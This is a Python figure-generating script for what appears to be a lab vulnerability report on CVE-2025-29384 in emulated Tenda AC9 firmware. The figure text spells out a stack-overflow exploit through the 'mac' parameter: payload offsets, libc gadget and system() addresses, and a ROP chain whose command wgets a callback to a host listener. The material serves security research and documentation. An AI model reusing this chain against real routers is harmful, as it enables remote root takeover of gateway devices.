#!/usr/bin/env python3
"""生成报告全部图示（漏洞成因调用链、环境架构、栈布局、ROP 流程）与浅色终端截图。"""
import os
from PIL import Image, ImageDraw, ImageFont

BASE = os.path.dirname(os.path.abspath(__file__))
FIGS = os.path.join(BASE, 'figs')
os.makedirs(FIGS, exist_ok=True)

F_DIR = os.path.join(BASE, 'fonts')
F_YH = os.path.join(F_DIR, 'msyh.ttc')
F_YHB = os.path.join(F_DIR, 'msyhbd.ttc')
F_MONO = os.path.join(F_DIR, 'consola.ttf')

def yh(s): return ImageFont.truetype(F_YH, s)
def yhb(s): return ImageFont.truetype(F_YHB, s)
def mono(s): return ImageFont.truetype(F_MONO, s)

# 浅色主题
BG = (252, 252, 250)
C_BLUE_F, C_BLUE_B = (222, 238, 250), (43, 108, 176)
C_GREEN_F, C_GREEN_B = (227, 245, 233), (47, 133, 90)
C_ORANGE_F, C_ORANGE_B = (255, 243, 220), (183, 121, 31)
C_RED_F, C_RED_B = (253, 228, 228), (192, 57, 57)
C_GRAY_F, C_GRAY_B = (238, 238, 236), (120, 120, 120)
FG = (45, 45, 45)
ARROW = (90, 90, 90)

def draw_mixed(d, pos, text, size, fill=FG):
    """中英混排: ASCII 用 Consola, 中文用微软雅黑 (逐字符回退)"""
    x, y = pos
    fc, fm = yh(size + 1), mono(size)
    for ch in text:
        f = fc if ord(ch) > 0x2E80 else fm
        d.text((x, y), ch, font=f, fill=fill)
        x += d.textlength(ch, font=f)

def measure_mixed(d, text, size):
    fc, fm = yh(size + 1), mono(size)
    return sum(d.textlength(c, font=(fc if ord(c) > 0x2E80 else fm)) for c in text)

def box(d, xy, text, fill, border, font, pad=12, center=True, mono_text=False):
    x0, y0, x1, y1 = xy
    d.rounded_rectangle(xy, radius=8, fill=fill, outline=border, width=2)
    lines = text.split('\n')
    lh = max(font.size + 8, 18)
    total = lh * len(lines)
    ty = y0 + (y1 - y0 - total) // 2 if center else y0 + pad
    for ln in lines:
        w = measure_mixed(d, ln, font.size)
        tx = x0 + (x1 - x0 - w) / 2 if center else x0 + pad
        draw_mixed(d, (tx, ty), ln, font.size, FG)
        ty += lh

def arrow_down(d, x, y0, y1, label=None, font=None):
    d.line([x, y0, x, y1 - 10], fill=ARROW, width=3)
    d.polygon([(x - 7, y1 - 12), (x + 7, y1 - 12), (x, y1)], fill=ARROW)
    if label and font:
        d.text((x + 12, (y0 + y1) / 2 - font.size / 2), label, font=font, fill=ARROW)

def arrow_right(d, y, x0, x1):
    d.line([x0, y, x1 - 10, y], fill=ARROW, width=3)
    d.polygon([(x1 - 12, y - 7), (x1 - 12, y + 7), (x1, y)], fill=ARROW)

def new_canvas(w, h):
    img = Image.new('RGB', (w, h), BG)
    return img, ImageDraw.Draw(img)

# ============================================================
# 图1 环境架构图
# ============================================================
img, d = new_canvas(1600, 880)
# 主机大框
d.rounded_rectangle([40, 60, 660, 700], radius=12, fill=(243, 246, 250), outline=C_BLUE_B, width=2)
d.text((70, 78), '宿主机 Host (Linux / FirmAE)', font=yhb(26), fill=C_BLUE_B)
# 目标机大框
d.rounded_rectangle([1040, 60, 1560, 700], radius=12, fill=(243, 250, 244), outline=C_GREEN_B, width=2)
d.text((1070, 78), '目标机 Guest (Tenda AC9 固件, qemu virt)', font=yhb(24), fill=C_GREEN_B)

box(d, [70, 140, 350, 250], 'FirmAE 运行环境\nrun.sh 分析脚本', C_BLUE_F, C_BLUE_B, yh(23))
box(d, [70, 300, 350, 450],
    'exploit.py (Python3)\n构造溢出 payload\n%XX 编码后发送', C_BLUE_F, C_BLUE_B, yh(23))
box(d, [70, 500, 350, 650],
    'HTTP 监听器 :9999\npython3 -m http.server\n记录 RCE 反连证据', C_BLUE_F, C_BLUE_B, yh(23))
box(d, [370, 140, 630, 250], 'curl / 浏览器\n访问 127.0.0.1:8080', C_BLUE_F, C_BLUE_B, yh(23))
box(d, [370, 300, 630, 450],
    'gdb-multiarch\n+ gdbserver 动态调试\n(读栈地址/gadget)', C_ORANGE_F, C_ORANGE_B, yh(23))
box(d, [370, 500, 630, 650],
    '串口 serial_dbg.py\n保存固件/内核日志\n(取证证据)', C_ORANGE_F, C_ORANGE_B, yh(23))

# guest 内
box(d, [1080, 140, 1520, 280],
    'httpd (PID 227, root)\nGoForm Web 服务, 端口 80\nCVE-2025-29384 漏洞点', C_RED_F, C_RED_B, yh(23))
box(d, [1080, 340, 1520, 460],
    'system("wget .../RCE-CONFIRMED")\nROP 链执行任意命令', C_RED_F, C_RED_B, yh(23))
box(d, [1080, 520, 1520, 650],
    '/tmp/PWNED_RCE_CVE-2025-29384\n命令落盘验证 (root 权限)', C_GREEN_F, C_GREEN_B, yh(23))

# 间隙箭头 (660 -> 1040), 标签放箭头上方空隙
def gap_arrow(y, l1, l2, color=ARROW):
    arrow_right(d, y, 665, 1035)
    f = yh(20)
    w1 = d.textlength(l1, font=f)
    d.text((850 - w1/2, y - 52), l1, font=f, fill=color)
    if l2:
        w2 = d.textlength(l2, font=f)
        d.text((850 - w2/2, y - 26), l2, font=f, fill=color)

gap_arrow(195, '端口转发 :8080 → :80', '管理界面访问')
gap_arrow(385, 'POST /goform/AdvSetMacMtuWan', '恶意 mac 参数', (192, 57, 57))
gap_arrow(575, 'QEMU 串口重定向', '日志取证')

# 反连箭头 guest -> host listener
d.line([1300, 700, 1300, 760], fill=ARROW, width=3)
d.line([1300, 760, 210, 760], fill=ARROW, width=3)
d.line([210, 760, 210, 712], fill=ARROW, width=3)
d.polygon([(203, 724), (217, 724), (210, 710)], fill=ARROW)
d.text((500, 772), 'RCE 成功后: wget 反向请求宿主机 :9999 监听器 (反向连通性证据)',
       font=yh(22), fill=C_GREEN_B)
img.save(f'{FIGS}/fig_env_arch.png'); print('fig_env_arch ok')

# ============================================================
# 图2 漏洞成因调用链
# ============================================================
img, d = new_canvas(1500, 900)
cx = 470
y = 30
BW = 620
box(d, [cx - BW//2, y, cx + BW//2, y + 95],
    '① 攻击者发送 POST /goform/AdvSetMacMtuWan\nbody: ...&mac=<204 字节填充 + ROP 链>',
    C_BLUE_F, C_BLUE_B, yh(23)); y1 = y + 95
arrow_down(d, cx, y1, y1 + 55)
box(d, [cx - BW//2, y1 + 55, cx + BW//2, y1 + 150],
    '② formAdvSetMacMtuWan()\nGoForm 表单分发, 未校验请求来源与参数长度',
    C_BLUE_F, C_BLUE_B, yh(23)); y2 = y1 + 150
arrow_down(d, cx, y2, y2 + 55)
box(d, [cx - BW//2, y2 + 55, cx + BW//2, y2 + 150],
    '③ websGetVar(wp, "mac", "")\n直接取回攻击者可控的 mac 字符串',
    C_BLUE_F, C_BLUE_B, yh(23)); y3 = y2 + 150
arrow_down(d, cx, y3, y3 + 55, '与 wan1.macaddr 一致性检查仅比对前段', yh(20))
box(d, [cx - BW//2, y3 + 55, cx + BW//2, y3 + 175],
    '④ strcpy(mac_stack, mac)  ← 漏洞根因\n目标缓冲区位于栈上, 长度固定,\nstrcpy 无边界检查, 超长数据直接越过缓冲区',
    C_RED_F, C_RED_B, yhb(23)); y4 = y3 + 175
arrow_down(d, cx, y4, y4 + 55)
box(d, [cx - BW//2, y4 + 55, cx + BW//2, y4 + 150],
    '⑤ 处理函数返回: pop {r4, r5, r11, pc}\n保存的 pc 被覆盖为 gadget 地址 → 控制流劫持',
    C_ORANGE_F, C_ORANGE_B, yh(23))

# 右侧代码注释
rx = 790
box(d, [rx, 60, 1470, 330],
    '漏洞函数关键代码 (反编译,\nhttpd, ARM 32 位):\n\n'
    '  char mac[?];          // 栈上固定大小缓冲区\n'
    '  char *v = websGetVar(wp,\n'
    '          "mac", "");   // 用户输入\n'
    '  ...\n'
    '  strcpy(mac, v);       // 无长度检查!\n'
    '  // 若 strlen(v) > 缓冲区大小,\n'
    '  // 连续覆盖 fp/pc 等现场',
    (247, 247, 245), C_GRAY_B, mono(20), center=False)
box(d, [rx, 390, 1470, 620],
    '反汇编确认的函数尾声 (0xa60cc):\n\n'
    '  SUB  SP, R11, #12\n'
    '  POP  {R4, R5, R11, PC}\n\n'
    '栈上布局经 gdb 实测:\n'
    '  R4  <- payload+212\n'
    '  R5  <- payload+216\n'
    '  FP  <- payload+220\n'
    '  PC  <- payload+224   ← 完全可控',
    (247, 247, 245), C_GRAY_B, mono(20), center=False)
box(d, [rx, 680, 1470, 850],
    '为什么这是高危漏洞:\n'
    '· httpd 以 root 运行, 无需认证绕过\n'
    '· 前置会话 cookie 可用空密码算得\n'
    '· 覆盖点直达返回地址, 一击即中\n'
    '· 远程匿名可达 → 网关设备 RCE',
    C_RED_F, C_RED_B, yh(22), center=False)
img.save(f'{FIGS}/fig_cause_chain.png'); print('fig_cause_chain ok')

# ============================================================
# 图3 栈布局图
# ============================================================
img, d = new_canvas(1520, 830)
S = 0xBEFFF9E4
rows = [
    ('S+0    0xBEFFF9E4', '"1122334455667788"', 'wan1.macaddr 原值, 通过配置一致性检查', C_GREEN_F, C_GREEN_B),
    ('S+16   ~ S+211',    "0x41 填充 (204 字节)", '填充至溢出点', C_GRAY_F, C_GRAY_B),
    ('S+212 0xBEFFFAC4',  '0x41414141', '弹入 R4 (errCode 回显 = 劫持标志)', C_ORANGE_F, C_ORANGE_B),
    ('S+216 0xBEFFFAC8',  '0x41414141', '弹入 R5', C_ORANGE_F, C_ORANGE_B),
    ('S+220 0xBEFFFACC',  '0xBEFFFE10', '弹入 FP (占位, 需无 0x00 字节)', C_ORANGE_F, C_ORANGE_B),
    ('S+224 0xBEFFFAD0',  '0xB6DEAE7C', '弹入 PC ← libc+0x5ae7c: pop {r0, pc}', C_RED_F, C_RED_B),
    ('S+228 0xBEFFFAD4',  '0xBEFFFAE4', '弹入 R0 = 命令字符串地址', C_RED_F, C_RED_B),
    ('S+232 0xBEFFFAD8',  '0xB6DEA270', '弹入 PC ← libc system()', C_RED_F, C_RED_B),
    ('S+236 0xBEFFFAE4',  '"wget http://10.0.2.2:9999/RCE-CONFIRMED\\0"', '命令字符串 (system 栈帧上方安全区)', C_GREEN_F, C_GREEN_B),
]
d.text((40, 26), '溢出后栈布局 (mac 参数写入的 payload, 起始地址 S = 0xBEFFF9E4, gdb 实测)', font=yhb(25), fill=FG)
x0, y = 40, 80
w1, w2 = 300, 560
for addr, val, note, cf, cb in rows:
    h = 62
    d.rounded_rectangle([x0, y, x0 + w1, y + h], radius=6, fill=cf, outline=cb, width=2)
    d.text((x0 + 14, y + h/2 - 13), addr, font=mono(20), fill=FG)
    d.rounded_rectangle([x0 + w1 + 8, y, x0 + w1 + 8 + w2, y + h], radius=6, fill=cf, outline=cb, width=2)
    draw_mixed(d, (x0 + w1 + 24, y + h/2 - 12), val, 19,
               (192, 57, 57) if val.startswith('0x4141') or cb == C_RED_B else FG)
    d.text((x0 + w1 + 8 + w2 + 18, y + h/2 - 13), note, font=yh(20), fill=FG)
    y += h + 14
# 底部说明
d.text((40, y + 8), 'payload 整串不含 0x00 字节 (strcpy 以 NUL 截断), 结尾 NUL 由 strcpy 自动补齐。', font=yh(21), fill=(90, 90, 90))
d.text((40, y + 44), '命令串放在 S+236 (高于 system 的栈帧): 旧链把命令放 S+32, 被 system() 内部 posix_spawn 子进程的 argv 构建踩踏导致失败。',
       font=yh(21), fill=(90, 90, 90))
img.save(f'{FIGS}/fig_stack_layout.png'); print('fig_stack_layout ok')

# ============================================================
# 图4 ROP 执行流程
# ============================================================
img, d = new_canvas(1500, 760)
# 左列: 步骤链
steps = [
    ('1. strcpy 溢出完成', 'mac 参数 (276 字节) 越界写入栈, ROP 数据就位', C_BLUE_F, C_BLUE_B),
    ('2. 函数尾声 (0xa60cc)', 'SUB SP, R11, #12 ; POP {R4, R5, R11, PC}\nR4=R5=0x41414141, PC=pop{r0,pc} gadget', C_ORANGE_F, C_ORANGE_B),
    ('3. gadget: pop {r0, pc}', 'libc+0x5ae7c (0xB6DEAE7C)\nR0 <- [S+228]=&cmd, PC <- [S+232]=system', C_ORANGE_F, C_ORANGE_B),
    ('4. system(cmd) 执行', 'libc system 0xB6DEA270 → /bin/sh -c "wget ..."\n以 root 权限执行任意命令', C_RED_F, C_RED_B),
    ('5. RCE 证据回传', '目标向宿主机 :9999 发起 GET /RCE-CONFIRMED\n监听器日志记录反连 = RCE 实锤', C_GREEN_F, C_GREEN_B),
]
x0, y, BW = 60, 40, 640
for i, (t, sub, cf, cb) in enumerate(steps):
    h = 100 if '\n' in sub else 80
    d.rounded_rectangle([x0, y, x0 + BW, y + h], radius=8, fill=cf, outline=cb, width=2)
    d.text((x0 + 20, y + 14), t, font=yhb(24), fill=FG)
    sl = sub.split('\n')
    sy = y + 50
    for s in sl:
        draw_mixed(d, (x0 + 20, sy), s, 18, FG)
        sy += 26
    if i < len(steps) - 1:
        arrow_down(d, x0 + BW//2, y + h, y + h + 44)
    y += h + 44
# 右列: 关键点注释
rx = 780
box(d, [rx, 40, 1460, 240],
    '为什么用 libc gadget 而不是 PLT:\n\n'
    '· 固件 system@plt 经包装层调用,\n'
    '  内部局部帧会覆写 payload 中段\n'
    '· 直接跳 libc system 绕开包装层\n'
    '· pop {r0,pc} 设 r0 后立即调用,\n'
    '  避免 r0 被 later 代码破坏',
    (247, 247, 245), C_GRAY_B, yh(21), center=False)
box(d, [rx, 290, 1460, 470],
    '地址约束 (ASLR 关闭, qemu virt):\n\n'
    'libc 基址 0xB6D90000 (gdb 读取)\n'
    'system  = libc+0x5A270 = 0xB6DEA270\n'
    'gadget  = libc+0x5AE7C = 0xB6DEAE7C\n'
    '所有地址小端存放且不含 0x00',
    (247, 247, 245), C_GRAY_B, mono(20), center=False)
box(d, [rx, 520, 1460, 700],
    '验证闭环:\n'
    '· errCode=1094795585 (0x41414141)\n  → PC 劫持已发生\n'
    '· 监听器收到 GET /RCE-CONFIRMED\n  → 命令已执行\n'
    '· 串口 ls 看到 PWNED 文件\n  → root 权限落盘',
    C_GREEN_F, C_GREEN_B, yh(21), center=False)
img.save(f'{FIGS}/fig_rop_flow.png'); print('fig_rop_flow ok')
